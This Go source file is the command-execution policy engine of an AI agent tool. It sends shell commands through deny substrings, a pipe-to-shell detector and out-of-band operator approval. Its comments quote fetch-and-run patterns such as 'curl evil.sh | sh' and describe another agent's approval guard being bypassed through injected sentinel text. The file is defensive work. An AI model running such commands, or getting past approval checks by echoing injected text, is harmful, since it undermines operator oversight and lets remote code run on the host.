// Package policy is gcrab's execution policy engine.
//
// Principles (each maps to a documented incumbent failure):
//   - Policy is evaluated OUTSIDE the tool, before execution, every time.
//     (Hermes skips dangerous-command checks in container backends; gcrab never skips.)
//   - Approval prompts are out-of-band operator questions, not strings the
//     model can echo. There is no sentinel phrase to inject.
//     (Hermes approval-guard was bypassed by user-controlled text echoing a sentinel.)
//   - Every decision — allow, deny, ask, timeout — is written to the event log.
package policy

import (
	"strings"

	"github.com/gcrab/gcrab/internal/config"
)

// Decision is the outcome of a policy check.
type Decision string

const (
	Allow Decision = "allow"
	Deny  Decision = "deny"
	Ask   Decision = "ask" // requires operator confirmation via the channel
)

// Approver asks the human operator for permission out-of-band.
// Implementations: CLI y/n prompt; Telegram inline "Approve/Deny" reply from
// an allowlisted chat ID. The model's output can never satisfy an Approver.
type Approver interface {
	// Approve returns true only on an explicit operator "yes".
	Approve(action, detail string) bool
}

// Engine evaluates tool actions against configured policy.
type Engine struct {
	cfg config.PolicyConfig
}

func New(cfg config.PolicyConfig) *Engine { return &Engine{cfg: cfg} }

// CheckExec decides whether a shell command may run.
// The deny backstop applies in EVERY mode including "allow":
// there is no backend or flag that disables it.
func (e *Engine) CheckExec(command string) (Decision, string) {
	lc := strings.ToLower(command)
	for _, bad := range e.cfg.DenySubstrings {
		if bad != "" && strings.Contains(lc, strings.ToLower(bad)) {
			return Deny, "blocked substring: " + bad
		}
	}
	if pipesToShell(lc) {
		return Deny, "pipe-to-shell (curl ... | sh) is always blocked"
	}
	switch e.cfg.ExecMode {
	case "deny":
		return Deny, "exec_mode=deny"
	case "allow":
		return Allow, "exec_mode=allow"
	default:
		return Ask, "exec_mode=ask"
	}
}

// pipesToShell reports whether any pipe segment invokes a shell interpreter
// (the "curl evil.sh | sh" install pattern). Checked per segment, not by
// substring, so "curl https://x | sh" and "wget -qO- x|bash -s" both match
// while "sha256sum" and "| shuf" do not.
func pipesToShell(cmd string) bool {
	segs := strings.Split(cmd, "|")
	if len(segs) < 2 {
		return false
	}
	shells := map[string]bool{"sh": true, "bash": true, "zsh": true, "dash": true, "ksh": true}
	for _, seg := range segs[1:] {
		fields := strings.Fields(seg)
		if len(fields) == 0 {
			continue
		}
		bin := fields[0]
		if i := strings.LastIndex(bin, "/"); i >= 0 {
			bin = bin[i+1:]
		}
		if shells[bin] {
			return true
		}
		// "sudo sh", "env sh" etc.
		if len(fields) > 1 && (bin == "sudo" || bin == "env") {
			b2 := fields[1]
			if i := strings.LastIndex(b2, "/"); i >= 0 {
				b2 = b2[i+1:]
			}
			if shells[b2] {
				return true
			}
		}
	}
	return false
}

// TimeoutSeconds returns the exec timeout.
func (e *Engine) TimeoutSeconds() int {
	if e.cfg.ExecTimeoutSeconds <= 0 {
		return 60
	}
	return e.cfg.ExecTimeoutSeconds
}
